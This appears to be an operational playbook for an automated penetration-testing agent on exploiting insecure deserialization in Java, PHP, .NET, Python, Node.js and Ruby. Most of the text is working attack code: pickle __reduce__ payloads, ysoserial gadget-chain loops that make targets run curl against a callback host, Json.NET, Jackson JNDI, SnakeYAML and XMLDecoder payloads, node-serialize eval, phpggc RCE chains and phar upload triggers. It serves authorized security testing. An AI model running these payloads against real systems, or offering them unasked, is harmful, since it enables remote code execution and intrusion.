---
name: insecure-deserialization
category: vulnerabilities
description: Executable insecure deserialization procedure across Java, PHP, .NET, Python, Node.js and Ruby with byte-stream fingerprinting, gadget selection, out-of-band confirmation, blind channels, a decision tree, the evidence bar and the platform handoff.
depends_on: [blind-oracle-harness, insecure-file-uploads]
aliases: ["cookie decodes to json", "trusted serialized cookie"]
---

# Insecure Deserialization

Every major language ships a "deserialize arbitrary object" API that becomes code execution when the attacker controls the byte stream: the app takes attacker-supplied bytes, rebuilds an object graph, and magic methods, constructors and callbacks fire during reconstruction with attacker-chosen state. Detection is cheap (magic bytes plus one canary), exploitation is a classpath and library question, and the report needs the primitive observed on target bytes, never a version string.

The procedure: fingerprint the format, prove the parser runs on your bytes with a canary or an error shape, pick a chain that exists on the target runtime, then convert the primitive into data or command output and state the exact side effect.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Session cookie blob | "Only our serializer can produce this value" | base64 or hex blob decodes to a serialized object; a mutated byte changes the response or the error | Decode and fingerprint, then re-encode the same object unchanged |
| Hidden form field (ViewState) | "The framework signed the form so the client cannot touch it" | `__VIEWSTATE` base64 blob; a one-byte change produces a MAC or deserialization error | Tamper one byte, classify the error, then look for the machine key |
| JSON type selector (`$type`, `@type`, `@class`) | "The schema fixes the type" | Changing the selector produces a class-loading or constructor error, or a changed response | Send an existing harmless type, then a JDK or library type |
| Structured protocol body (RSC/Flight, SOAP, AMF, WCF) | "Only the framework client speaks this protocol" | A hand-crafted body reaches the same handler as the framework client | Capture one framework body, replay with one field mutated, then inventory the version |
| Webhook and callback builders | "The body is data we forward, not code we run" | The service deserializes the posted body to inspect or transform it | Put the selector in a nested field, not at the top level |
| YAML config parsing | "YAML is configuration, and configuration is trusted" | `!!python/object`, `!!javax.script` or `!ruby/object` tags are resolved | Add the tag to a field the app already parses as YAML |
| Uploaded file metadata (phar) | "An upload is inert until something reads it" | A `phar://` path or a stat on the uploaded file unserializes its metadata | Find a filesystem call that takes the user path |
| Cache and queue trust | "Only our code writes Redis, Memcached or the queue" | A reader deserializes whatever is in the store, including attacker-written values | Write a serialized value into the store, then hit the reader |
| Leaked signing or encryption key | "The session is signed, so it cannot be forged" | A stacktrace, debug page or repository exposes the key; a forged cookie is accepted | Forge a benign object first, then a gadget |
| Sandbox context object | "The sandbox blocks dangerous names" | A permitted object exposes a deserialization method (`parse_raw`, `__reduce__`, `open`) | Enumerate context objects, prove with a marker payload |
| Async and scheduled consumers | "The API path is authenticated" | A queued, bot or cron path deserializes later in a weaker context | Deliver through the store or job the consumer reads |
| Class allowlist | "Only listed classes can be instantiated" | An allowed intermediate class reaches the blocked one through a proxy or handle | Look for proxy, reference and handle classes in the allowlist |
| Signed container around serialized data | "The signature covers the payload" | The parser runs before or independently of the signature check | Mutate inside the envelope and compare parse errors |
| Prototype pollution | "JSON.parse is safe because it is not a deserializer" | `__proto__` in a merge pollutes the prototype that a spawn gadget reads | Find the merge, then find the gadget on the page that uses the polluted key |
| Legacy RPC and AMF | "That protocol is gone" | `/messagebroker/amf`, `/flex2gateway`, T3 or IIOP still parses typed objects | Decode the type markers, send a known class alias |
| Pre-auth deserialization | "Authentication protects the object API" | The sink runs while building the session, before the auth check | Send the blob with no session at all |
| Import and preview pipelines | "Only admins can import" | An import, preview or converter route deserializes object fields server-side | Find the lowest-privilege route into the same importer |
| Framework protocol version window | "We are on a patched version" | An advisory names a version range for a default-config deserialization RCE | Inventory versions, then verify exploitability with a canary, never by spraying |

## Attack Surface

**Runtimes and serializers**

- Java: `ObjectInputStream` blobs, RMI and JMX, T3 and IIOP, SOAP and AMF, XStream, Jackson and Fastjson default typing, SnakeYAML
- PHP: `unserialize()`, PHP session files, phar metadata, Laravel, Symfony, Monolog and Guzzle POP chains
- .NET: BinaryFormatter, ViewState and ObjectStateFormatter, Json.NET `TypeNameHandling`, .NET remoting with `TypeFilterLevel.Full`, MSMQ
- Python: pickle, `yaml.load`, jsonpickle, shelve, marshal, dill, Django and Flask sessions
- Node.js: node-serialize, vm2 escapes, prototype pollution reaching `child_process`
- Ruby: `Marshal.load`, `YAML.load`, `JSON.load`, `Psych.unsafe_load`, ERB gadgets

**Where the bytes arrive**

- Cookies and headers carrying base64 or hex session blobs, and URL parameters carrying serialized state
- API bodies with `Content-Type: application/x-java-serialized-object`, `application/x-python-pickle`, `application/yaml`, MessagePack or a typed binary protocol
- .NET ViewState hidden fields, SOAP envelopes and binary RPC
- File uploads accepting `.pickle`, `.yml`, `.rb`, `.php` session files, or a phar disguised as an image
- Cache and queue backends the attacker can write to: Redis, Memcached, Kafka, SQS and job stores
- Framework data protocols a browser or mobile client speaks: RSC/Flight, AMF, SOAP, XML-RPC
- Webhook and callback builders that deserialize the posted body, and async or scheduled consumers
- Admin-only import, preview and conversion routes

## Discovery Signals

Any blob over 40 characters is worth decoding. Magic bytes are the fastest signal: a value starting `rO0AB`, `AC ED 00 05`, `\x80\x02` or `\x04\x08` is worth ten minutes before any other theory.

| Signal | What it indicates | Priority |
|---|---|---|
| `rO0AB` in a base64 blob (cookie, header, param) | Java serialized object (`AC ED 00 05`) | Immediate |
| `Content-Type: application/x-java-serialized-object` | Java ObjectInputStream endpoint | Immediate |
| `O:N:"ClassName"` or `a:N:{` in a cookie or param | PHP `unserialize()` sink | Immediate |
| `__VIEWSTATE` hidden field or cookie | .NET ObjectStateFormatter, needs the machine key | High |
| `$type` key in a JSON request or response | Json.NET TypeNameHandling enabled (AppSheet webhook pattern) | Immediate |
| `@type` or `@class` in a JSON body | Jackson or Fastjson polymorphic typing | Immediate |
| `\x80\x02` through `\x80\x05` in a decoded blob | Python pickle protocol | Immediate |
| `!!python/object` or `!!javax.script` in YAML | Unsafe `yaml.load` or SnakeYAML | Immediate |
| `/messagebroker/amf`, `/flex2gateway` URL path | Apache BlazeDS AMF endpoint (CVE-2017-5641) | High |
| `SESSION_SERIALIZER = PickleSerializer` in a stacktrace | Django pickle session, RCE with a leaked key (Facebook Sentry) | Immediate |
| `\x04\x08` magic bytes in a decoded blob | Ruby `Marshal.load` | High |
| `_$$ND_FUNC$$_` in a JSON value | node-serialize, always RCE | Immediate |

## Format fingerprint matrix

Decode every base64 or hex blob over 40 characters. Match the magic bytes to pick the generator and the exploitation path; a format guess without a fingerprint is how rounds are wasted.

| Format | Magic bytes or pattern | Language | Primary tool | Common location |
|---|---|---|---|---|
| Java native | `AC ED 00 05` (`rO0AB` base64) | Java | ysoserial, marshalsec | Cookies, RMI, JMX, SOAP, AMF |
| PHP serialize | `O:N:"Class"` / `a:N:{` | PHP | phpggc | Cookies, session files, cache |
| Python pickle | `\x80\x02`..`\x80\x05` binary or `(c` protocol 0 | Python | hand-craft | Cookies, Redis, Celery, ML pipelines |
| Ruby Marshal | `\x04\x08` | Ruby | universal chain | Cookies, Rails sessions, Redis |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF` | C# | ysoserial.net | ViewState, remoting, MSMQ |
| .NET ViewState | `__VIEWSTATE=` base64 blob | C# | ysoserial.net | ASP.NET hidden form fields |
| Json.NET (`$type`) | `{"$type":"..."}` in JSON | C# | ysoserial.net | API bodies, webhook configs |
| YAML (unsafe) | `!!python/object`, `!!javax.script` | Java, Python, Ruby | SnakeYAML and PyYAML gadgets | Config files, K8s manifests, CI/CD |
| Jackson (`@type`) | `{"@type":"..."}` or `{"@class":"..."}` | Java | marshalsec | REST APIs, microservices |
| MessagePack (typed) | `\xc7` ext type marker | Multi | format-specific | Binary APIs, game backends |
| AMF | `\x00\x03` (AMF3) | Java, Flash | BlazeDS exploits | Legacy Flex endpoints |
| node-serialize | `_$$ND_FUNC$$_` prefix | Node.js | direct payload | Express session stores |

```bash
# decode and fingerprint before sending a payload: base64, URL-encoded base64 and hex are all live
BLOB='rO0ABXNy...'
printf '%s' "$BLOB" | base64 -d 2>/dev/null | xxd | head -2
python3 - <<'PY'
import base64, binascii, gzip, urllib.parse
val = open('/tmp/blob.txt').read().strip()
wrappings = {}
for name, fn in [
    ('b64', lambda v: base64.b64decode(v + '=' * (-len(v) % 4), validate=False)),
    ('urlb64', lambda v: base64.b64decode(urllib.parse.unquote(v), validate=False)),
    ('hex', binascii.unhexlify),
]:
    try:
        wrappings[name] = fn(val)
    except Exception as e:
        print(name, 'not this wrapping:', e)
for name, raw in wrappings.items():
    for _ in range(2):
        if raw[:2] == b'\x1f\x8b':
            try:
                raw = gzip.decompress(raw)
            except Exception:
                break
    print(name, len(raw), raw[:24].hex())
PY
```

## Gadget chain matrix

The chain decides whether the primitive becomes RCE. Select from the libraries on the target
classpath or runtime; walk the list before concluding.

| Language | Library or runtime | Gadget chain | Tool | Impact |
|---|---|---|---|---|
| Java | Commons Collections 1 to 7 | `InvokerTransformer` chain | ysoserial CC1 to CC7 | RCE |
| Java | Commons BeanUtils | `BeanComparator` chain | ysoserial CommonsBeanutils1 | RCE |
| Java | Spring Framework | `MethodInvokeTypeProvider` | ysoserial Spring1 and Spring2 | RCE |
| Java | Groovy | `MethodClosure` | ysoserial Groovy1 | RCE |
| Java | JDK only, no dependencies | proxy plus `AnnotationInvocationHandler` | ysoserial Jdk7u21 | RCE |
| Java | SnakeYAML | `ScriptEngineManager` plus `URLClassLoader` | marshalsec | RCE (K8s, Hyperledger) |
| Java | Any, detection only | `java.net.URL` DNS lookup | ysoserial URLDNS | DNS callback |
| PHP | Monolog 1 to 3 | `BufferHandler` reaching `eval()` | phpggc Monolog/RCE1 to RCE6 | RCE |
| PHP | Laravel | `PendingBroadcast` chain | phpggc Laravel/RCE1 to RCE12 | RCE |
| PHP | Symfony | `FilteredInputStream` write | phpggc Symfony/FW1, RCE1 to RCE4 | RCE or file write |
| PHP | Guzzle | `FnStream` reaching `__destruct` | phpggc Guzzle/FW1 | File write |
| Python | stdlib pickle | `__reduce__` to `os.system` | hand-craft | RCE (Facebook Sentry) |
| Python | PyYAML | `!!python/object/apply:os.system` | hand-craft | RCE (K8s Gubernator) |
| Ruby | ERB and Deprecation | `DeprecatedInstanceVariableProxy` to ERB | universal chain | RCE (Rails sessions) |
| Ruby | Gem::Requirement | `Gem::DependencyList` chain | universal chain | RCE |
| .NET | PresentationFramework | `ObjectDataProvider` to `Process.Start` | ysoserial.net | RCE (AppSheet webhook) |
| .NET | mscorlib | `TypeConfuseDelegate` | ysoserial.net | RCE |
| .NET | System.Management | `PSObject` chain | ysoserial.net | RCE |
| .NET | WindowsIdentity | `ClaimsIdentity` chain | ysoserial.net | RCE |

## Required probe matrix (completion gate)

A deserialization cell is complete only when every row below has a verdict with the artifact for it. One decoded blob is not a tested sink, and a missing row is a respawn, not a negative.

| Probe | What it proves |
|---|---|
| `decode` | The blob is base64, hex, URL-encoded base64 or nested; the decoded bytes fingerprint to a known format |
| `parser-reached` | An error class, timing class or canary shows the target parser consumed your bytes |
| `negative-control` | The same canary as a plain body produces no callback, so the hit came from deserialization and not body scanning |
| `chain-exists` | At least one library on the target classpath or runtime matches a gadget, proven by a canary or a marker object |
| `context` | Whether the sink is pre-auth, authenticated, async, second-order or inside a sandbox, and which identity it runs as |
| `blind-channel` | A DNS, HTTP or time channel when nothing is reflected, with the token and the hit recorded |
| `effect` | A benign marker object for the primitive, then command output or a file write for impact |
| `retest` | The winning payload re-sent after a fix or from a second endpoint, so the claim is not a one-off |

Rules for the gate:

- A 500 on a malformed blob is not a parser-reached verdict; find the error class or the callback.
- A gadget canary that fires proves the chain and the classpath, never the impact.
- A version inside an advisory window is an inventory fact; it reaches the matrix only when a canary proves exploitation.
- Record the matrix in the run notes; `record_fact` carries the row, the payload and the observed line.

## Decision tree

```
a blob over 40 chars, or a JSON type selector in a request
|-- magic bytes match a known format
|   |-- parsed content or an error class is returned in band
|   |   +-- IN-BAND: error-shape differential, then marker object, then gadget (Tests 3 to 8)
|   |-- nothing reflected, egress allowed
|   |   +-- OOB: mint a token and embed a DNS or HTTP primitive, poll the hits (Test 2)
|   |-- no egress, no reflection
|   |   +-- blind: time delay or file-write marker, then fetch the written file (Test 9)
|   +-- rejected before parsing (415, 404, WAF page)
|       +-- transport: try the binary content type, all three wrappings, then a nested container
|-- magic bytes unknown but the value is base64, hex or URL-encoded
|   +-- decode recursively (double base64, gzip, URL decode) before giving up on the blob
|-- JSON type selector present
|   |-- a JDK or library class is accepted
|   |   +-- classpath fingerprint from the error text, then the gadget matrix (Test 3)
|   +-- the top-level selector is rejected but nested objects are accepted
|       +-- move the selector one level down (AppSheet webhook pattern) and retest
+-- no visible blob anywhere
    +-- enumerate: cookies, hidden fields, cache writes, queue messages, uploads, framework
        protocol bodies and webhook payloads; a candidate with no probe is a respawn, not a negative
```

## Probe harness

Save this once; every block below uses it, so each test differs only in payload and interpretation. Stdlib only, so it runs in the image.

```bash
cat > /tmp/obs_deser.py <<'PY'
import base64, hashlib, os, statistics, time, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example")
HEADERS = {"User-Agent": "Mozilla/5.0 (compatible; obsidra-deser/1)"}

MAGIC = [
    (b"\xac\xed\x00\x05", "java-native", "ysoserial or marshalsec"),
    (b"\x80\x02", "python-pickle-2", "pickle.loads"),
    (b"\x80\x03", "python-pickle-3", "pickle.loads"),
    (b"\x80\x04", "python-pickle-4", "pickle.loads"),
    (b"\x80\x05", "python-pickle-5", "pickle.loads"),
    (b"\x04\x08", "ruby-marshal", "Marshal.load"),
    (b"\x00\x01\x00\x00\x00\xff\xff\xff\xff", "dotnet-binaryformatter", "ysoserial.net"),
    (b"\x00\x03", "amf3", "BlazeDS"),
]

def magic(raw):
    for sig, name, tool in MAGIC:
        if raw.startswith(sig):
            return name, tool
    text = raw[:64].decode("latin-1", "replace")
    markers = [
        ("rO0AB", "java-native-b64", "ysoserial"),
        ("O:", "php-serialize", "phpggc"),
        ("a:", "php-serialize", "phpggc"),
        ("$type", "json.net", "ysoserial.net"),
        ("@type", "jackson-or-fastjson", "marshalsec"),
        ("@class", "jackson-or-fastjson", "marshalsec"),
        ("!!python/object", "pyyaml-unsafe", "hand-craft"),
        ("!ruby/object", "ruby-yaml", "Psych.unsafe_load"),
        ("_$$ND_FUNC$$_", "node-serialize", "plain string"),
    ]
    for pat, name, tool in markers:
        if pat in text:
            return name, tool
    return "unknown", None

def probe(path, body=None, method=None, headers=None, timeout=30.0):
    url = BASE + path
    m = method or ("POST" if body is not None else "GET")
    req = urllib.request.Request(url, data=body, method=m,
                                 headers={**HEADERS, **(headers or {})})
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, dict(r.headers)
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, dict(e.headers or {})
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "ms": int((time.monotonic() - t0) * 1000),
                "raw": b"", "err": repr(e)}
    return {"status": code, "len": len(raw), "sha": hashlib.sha256(raw).hexdigest()[:16],
            "ms": int((time.monotonic() - t0) * 1000), "raw": raw, "hdrs": hdrs}

def fmt(d):
    err = " err=" + d["err"] if d.get("err") else ""
    return "status=%s len=%s sha=%s ms=%s%s" % (d["status"], d["len"], d["sha"], d["ms"], err)

def b64(raw):
    return base64.b64encode(raw).decode()

def urlb64(raw):
    return urllib.parse.quote(base64.b64encode(raw), safe="")

def timed(fn, n=5):
    samples = [fn()["ms"] for _ in range(n)]
    return int(statistics.median(samples)), samples

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")
PY
```

Evidence rule for every block: keep the payload, the full `fmt()` row and the sample list. `record_fact` takes the one-line version of the same thing.

## Test 1: Capture, decode and fingerprint every blob

Three identical untouched requests first, then decode every candidate. A blob you cannot
reproduce byte for byte is not yet a deserialization candidate.

```bash
T=https://target.example
SESSION='<captured cookie value>'
# platform: the capture may already hold the sink; reuse it before sending anything again
# traffic_search(host="target.example", contains="/api/", body_contains="rO0AB")
# traffic_get(id="<row id>")      # raw request and response pair
# traffic_blob(hash="<sha256>")   # when traffic_get shows @blob sha256:<hash>

for i in 1 2 3; do
  curl -sS -D "/tmp/base.$i.h" -o "/tmp/base.$i" \
    -w 'status=%{http_code} len=%{size_download} ttfb=%{time_starttransfer}\n' \
    -H "Cookie: session=$SESSION" -H 'User-Agent: obsidra-deser/1' "$T/account"
done
sha256sum /tmp/base.1 /tmp/base.2 /tmp/base.3
grep -iE '^(set-cookie|content-type|etag|x-powered-by|server):' /tmp/base.1.h
```

```bash
# place the same decoded object in every carrier the app accepts and compare response classes
printf '%s' "$SESSION" > /tmp/blob.txt
python3 - <<'PY'
exec(open('/tmp/obs_deser.py').read())
raw = base64.b64decode(open('/tmp/blob.txt').read().strip() + '=' * (-len(open('/tmp/blob.txt').read().strip()) % 4))
print("format:", magic(raw))
carriers = [
    ("cookie", {"Cookie": "session=" + b64(raw)}, None, "/account"),
    ("header", {"X-Session": b64(raw)}, None, "/api/session"),
    ("form", {"Content-Type": "application/x-www-form-urlencoded"},
     ("prefs=" + urlb64(raw)).encode(), "/api/prefs"),
]
for name, hdrs, body, path in carriers:
    print(name, fmt(probe(path, body=body, headers=hdrs)))
PY
```

Rules for this test:

- Test base64, hex and URL-encoded base64; a value that fails one wrapper often works as another.
- Re-encode the decoded bytes unchanged and resend: an identical response proves the server reads
  the object rather than comparing strings.
- Then change one field inside the object graph (a length, a class name, one property) and keep the
  error or the response change. That is the first in-band parser-reached artifact.
- A base64 token that is a random session id has no magic bytes and no internal structure; decode
  it once and move on.

## Test 2: Out-of-band format confirmation and the negative control

A callback proves the parser reached attacker bytes without needing any reflection. It is the
quietest confirmation and the first payload to try, and it never requires a valid gadget chain.

```bash
# platform: mint a collaborator before every blind probe
# oob_create(purpose="deserialization confirmation on /api/import", ttl_minutes=45)
# read configured first; then embed url (HTTP) or token.host_hint (DNS label)
OAST='http://<token>.<host_hint>'

# in-image: python pickle that fetches the collaborator URL during load
python3 - <<'PY'
import base64, os, pickle, urllib.request
OAST = os.environ["OAST"]
class HttpProbe:
    def __reduce__(self):
        return (urllib.request.urlopen, (OAST + "/pickle",))
raw = pickle.dumps(HttpProbe(), protocol=4)
open("/tmp/pickle.oob.raw", "wb").write(raw)
open("/tmp/pickle.oob.b64", "wb").write(base64.b64encode(raw))
PY
curl -sS -o /tmp/oob.raw.out -w 'raw status=%{http_code} len=%{size_download} total=%{time_total}\n' \
  --data-binary @/tmp/pickle.oob.raw -H 'Content-Type: application/x-python-pickle' "$T/api/import"
curl -sS -o /tmp/oob.b64.out -w 'b64 status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/pickle.oob.b64 -H 'Content-Type: application/json' "$T/api/import"

# negative control: the same URL as a plain body must NOT produce a hit; when it does, the
# finding is a URL fetcher (SSRF), not deserialization. This is the BlazeDS methodology.
curl -sS -o /dev/null -w 'control status=%{http_code}\n' \
  --data '{"url":"'"$OAST"'/control"}' -H 'Content-Type: application/json' "$T/api/import"
# platform: oob_hits(token="<token>", after_id=0, wait_seconds=60) until the hit arrives;
# record id, proto, remote_addr, host, path or headers and received_at for the proof.
```

```bash
# operator-install: the ysoserial jar is NOT baked into the image. The image carries a JRE,
# so a fetched jar runs in-image. Fetch it once from a host with network.
curl -sSLo /tmp/ysoserial.jar https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar
java -jar /tmp/ysoserial.jar URLDNS "http://<token>.<host_hint>/urldns" > /tmp/urldns.bin
base64 -w0 /tmp/urldns.bin > /tmp/urldns.b64
curl -sS -o /tmp/urldns.out -w 'body status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/urldns.bin \
  -H 'Content-Type: application/x-java-serialized-object' "$T/api/session"
curl -sS -o /tmp/urldns.cookie -w 'cookie status=%{http_code}\n' \
  -H "Cookie: session=$(cat /tmp/urldns.b64)" "$T/account"
```

```bash
# in-image fallback when the jar cannot be fetched: a native stream that only proves the
# parser reads it. AC ED 00 05 is the Java magic, 79 is TC_RESET, 70 is TC_NULL.
python3 - <<'PY'
open('/tmp/java.reset.bin', 'wb').write(bytes.fromhex('aced00057970'))
open('/tmp/java.garbage.bin', 'wb').write(bytes.fromhex('aced0005') + b'not-a-stream')
PY
curl -sS -o /tmp/java.reset.out -w 'reset status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/java.reset.bin \
  -H 'Content-Type: application/x-java-serialized-object' "$T/api/session"
curl -sS -o /tmp/java.garbage.out -w 'garbage status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/java.garbage.bin \
  -H 'Content-Type: application/x-java-serialized-object' "$T/api/session"
grep -oE 'java\.io\.[A-Za-z]+|StreamCorruptedException|InvalidClassException' \
  /tmp/java.reset.out | sort -u
# a java.io error class proves an ObjectInputStream read the bytes. If neither the jar nor a
# gadget can be obtained, record the confirmed parser and mark the chain as operator tooling,
# never as "not vulnerable".
```

```bash
# in-image: Json.NET OOB probe (plain JSON, no tooling needed; assembly versions may differ,
# ysoserial.net is the operator path that generates the exact match for the target framework)
curl -sS -o /tmp/jsonnet.oob.out -w 'jsonnet status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"DownloadString","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib","$values":["http://<token>.<host_hint>/jsonnet"]},"ObjectInstance":{"$type":"System.Net.WebClient, System"}}' \
  "$T/api/webhook"

# in-image: node-serialize evaluates _$$ND_FUNC$$_ during unserialize, so the callback fires
PAYLOAD='_$$ND_FUNC$$_function(){require("http").get("http://<token>.<host_hint>/node")}()'
curl -sS -o /tmp/node.oob.out -w 'node status=%{http_code}\n' \
  --data '{"session":"'"$PAYLOAD"'"}' -H 'Content-Type: application/json' "$T/api/login"
```

PHP and Ruby have no hand-craftable OOB gadget without a chain class: PHP needs a phpggc chain
(operator-install), including the assert-style confirmation chains that hit the collaborator, and
Ruby needs the universal ERB chain (operator-install interpreter). Their in-image confirmation is
the format probe in Tests 4 and 8; a format probe is a parser verdict, not an exploit verdict.

Rules for this test:

- DNS first, then HTTP: DNS survives egress filters that block direct HTTP.
- One token per format and per carrier so a hit attributes to one payload, not to the batch.
- Keep the negative control in the same capture: without it, a callback from a plain URL fetcher is
  misread as deserialization.

## Test 3: Java native streams and gadget chains

```bash
# 1) parser-reached: native stream to each carrier, then a class-change differential
curl -sS -o /tmp/java.cls.out -w 'status=%{http_code}\n' \
  --data-binary @/tmp/java.reset.bin \
  -H 'Content-Type: application/x-java-serialized-object' "$T/api/orders"
# 2) a WAF or content-type gate: try the same bytes as an encoded cookie and as a form field
printf 'x=%s' "$(base64 -w0 /tmp/java.reset.bin)" > /tmp/java.form
curl -sS -o /tmp/java.form.out -w 'form status=%{http_code}\n' \
  --data @/tmp/java.form -H 'Content-Type: application/x-www-form-urlencoded' "$T/api/orders"
# 3) gzip plus base64: endpoints that inflate the body see only compressed bytes
gzip -c /tmp/urldns.bin | base64 -w0 > /tmp/urldns.gz.b64
curl -sS -o /tmp/urldns.gz.out -w 'gz status=%{http_code}\n' \
  -H 'Content-Type: application/x-java-serialized-object' --data-binary @/tmp/urldns.gz.b64 "$T/api/session"
```

```bash
# operator-install: ysoserial jar (fetched once). Classpath dictates the chain, so walk the list
# before concluding anything; every failed chain is information about the classpath, not a negative.
for chain in CommonsCollections1 CommonsCollections2 CommonsCollections3 CommonsCollections4 \
             CommonsCollections5 CommonsCollections6 CommonsCollections7 CommonsBeanutils1 \
             Spring1 Spring2 Groovy1 Jdk7u21 ROME BeanShell1; do
  java -jar /tmp/ysoserial.jar "$chain" 'curl -sS http://<token>.<host_hint>/'"$chain" \
    > "/tmp/p.$chain" 2>/dev/null
  [ -s "/tmp/p.$chain" ] && echo "$chain $(wc -c < /tmp/p.$chain)"
done
# send the first chain that generated bytes; capture the pair and the callback
CHAIN=CommonsCollections5
curl -sS -o /tmp/cc.out -w 'chain status=%{http_code} len=%{size_download}\n' \
  --data-binary "@/tmp/p.$CHAIN" \
  -H 'Content-Type: application/x-java-serialized-object' "$T/api/session"
```

```bash
# Jackson, Gson and Fastjson polymorphic typing: the selector is the whole attack surface
curl -sS -o /tmp/jackson.out -w 'jackson status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<token>.<host_hint>:1389/x","autoCommit":true}' \
  "$T/api/orders"
# in-image confirmation: an ldap:// hostname is resolved and connected by the JNDI lookup, so a
# DNS or TCP hit on the collaborator proves the gadget reached the lookup. Full class loading
# needs an LDAP or RMI server (operator-install: marshalsec, JNDIExploit) plus a reachable class.
```

```bash
# SnakeYAML: !javax.script plus URLClassLoader fetches the jar during construction
curl -sS -o /tmp/snake.out -w 'snakeyaml status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/yaml' --data-binary @- "$T/api/config" <<'YAML'
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://<token>.<host_hint>/yaml.jar"]
  ]]
]
YAML
# in-image: the fetch is the confirmation (DNS or HTTP hit). Building the jar and the class is
# operator tooling (a JDK); without it, record the parser and the fetch, not RCE.

# XMLDecoder (older JDK class java.beans) accepts XML that constructs Java objects
curl -sS -o /tmp/xdec.out -w 'xmldecoder status=%{http_code}\n' \
  -H 'Content-Type: application/xml' --data-binary @- "$T/api/soap" <<'XML'
<java version="1.8.0" class="java.beans.XMLDecoder">
 <object class="java.lang.ProcessBuilder">
  <array class="java.lang.String" length="1"><void index="0"><string>id</string></void></array>
 </object>
</java>
XML
```

```bash
# AMF and BlazeDS: a legacy Flex endpoint still parses typed objects. 00 03 is AMF3.
curl -sS -o /tmp/amf.out -w 'amf status=%{http_code} len=%{size_download}\n' \
  --data-binary $'\x00\x03\x00\x00\x00\x01\x00\x04null' \
  -H 'Content-Type: application/x-amf' "$T/messagebroker/amf"
grep -iE 'amf|blazeds|flex' /tmp/amf.out | head -3
# exploitation uses a UnicastRef or JNDI gadget over the AMF body (operator tooling); the
# in-image verdict is 200 plus an AMF error class, which proves the endpoint parses AMF.
```

Rules for this test:

- Confirm with URLDNS before any RCE chain: exploitation before detection is how false negatives
  and noisy payloads happen.
- Walk the chain list in order from the gadget matrix; a chain that generates bytes proves the
  library is on the classpath only when the canary fires.
- An error naming a missing class is classpath enumeration, and it is evidence of parsing.
- JNDI gadget payloads prove reach at the lookup (DNS or TCP), not class loading; do not claim RCE
  from a DNS hit alone.

## Test 4: PHP object injection and POP chains

```bash
# in-image: format probes built as literal serialized strings, no PHP needed
python3 - <<'PY'
open('/tmp/php.missing.raw', 'wb').write(b'O:7:"Missing":0:{}')
open('/tmp/php.array.raw', 'wb').write(b'a:1:{i:0;s:3:"foo";}')
open('/tmp/php.missing.b64', 'wb').write(__import__('base64').b64encode(b'O:7:"Missing":0:{}'))
PY
# the same value in the three carriers a PHP app uses
curl -sS -o /tmp/php.cookie.out -w 'cookie status=%{http_code} len=%{size_download}\n' \
  -H "Cookie: prefs=$(cat /tmp/php.missing.b64)" "$T/profile"
python3 - <<'PY'
import urllib.parse
raw = open('/tmp/php.missing.raw', 'rb').read()
open('/tmp/php.missing.url', 'w').write(urllib.parse.quote(raw.decode('latin-1')))
PY
curl -sS -o /tmp/php.param.out -w 'param status=%{http_code} len=%{size_download}\n' \
  "$T/profile?prefs=$(cat /tmp/php.missing.url)"
curl -sS -o /tmp/php.ctrl.out -w 'control status=%{http_code} len=%{size_download}\n' \
  "$T/profile?prefs=foobar"
# a class-not-found error or a different response class for the serialized value is the parser
# verdict; the array probe keeps the same shape without a class name as the control.
```

```bash
# operator-install: php CLI is NOT in the image, and phpggc is a PHP program.
# apt-get install php-cli on the operator host, then generate chains there.
git clone --depth 1 https://github.com/ambionics/phpggc /opt/phpggc
/opt/phpggc/phpggc -l
/opt/phpggc/phpggc -b Monolog/RCE6 system 'id' > /tmp/php.monolog.b64
/opt/phpggc/phpggc Symfony/FW1 system 'curl -sS http://<token>.<host_hint>/php' > /tmp/php.symfony.raw
/opt/phpggc/phpggc Laravel/RCE1 system 'id' > /tmp/php.laravel.raw
# send the base64 chain where the app expects base64, the raw chain where it expects raw
curl -sS -o /tmp/php.chain.out -w 'chain status=%{http_code}\n' \
  -H "Cookie: prefs=$(cat /tmp/php.monolog.b64)" "$T/profile"
# Laravel encrypted cookies need the APP_KEY from a leak before the chain is accepted
```

Magic methods that fire, and what each needs in the chain:

- `__destruct()` fires on cleanup and is the most reliable trigger for object-injection.
- `__wakeup()` fires on unserialize and is the first hop for session and cache sinks.
- `__toString()` fires when the object is used as a string, often during logging.
- `__call()`, `__get()` and `__set()` fire inside the POP chain when a property or method is
  reached on an object that does not define it.

```bash
# phar metadata: a filesystem call on an uploaded path unserializes the archive metadata.
# Building a phar needs PHP (operator-install) or a prebuilt archive; the in-image part is the
# trigger, which is any user-controlled path reaching file_exists, is_dir, fopen or getimagesize.
curl -sS -o /dev/null -w 'upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.jpg;type=image/jpeg;filename=evil.jpg' "$T/api/upload"
curl -sS -o /tmp/phar.out -w 'trigger status=%{http_code} len=%{size_download}\n' \
  "$T/api/thumbnail?path=phar:///uploads/evil.jpg/x"
# extension filters do not stop phar://: the wrapper ignores the extension
printf 'GIF89a' > /tmp/evil.poly; cat /tmp/evil.phar >> /tmp/evil.poly 2>/dev/null || true
```

Rules for this test:

- The PHP session serializer matters: `session.serialize_handler=php_serialize` stores `O:`-shaped
  data in a plain session file, and `php` mode stores pipe-delimited values. Probe both shapes.
- phar construction genuinely needs PHP; without a PHP binary or a prebuilt archive, record the
  upload and path observations as facts and do not claim deserialization.
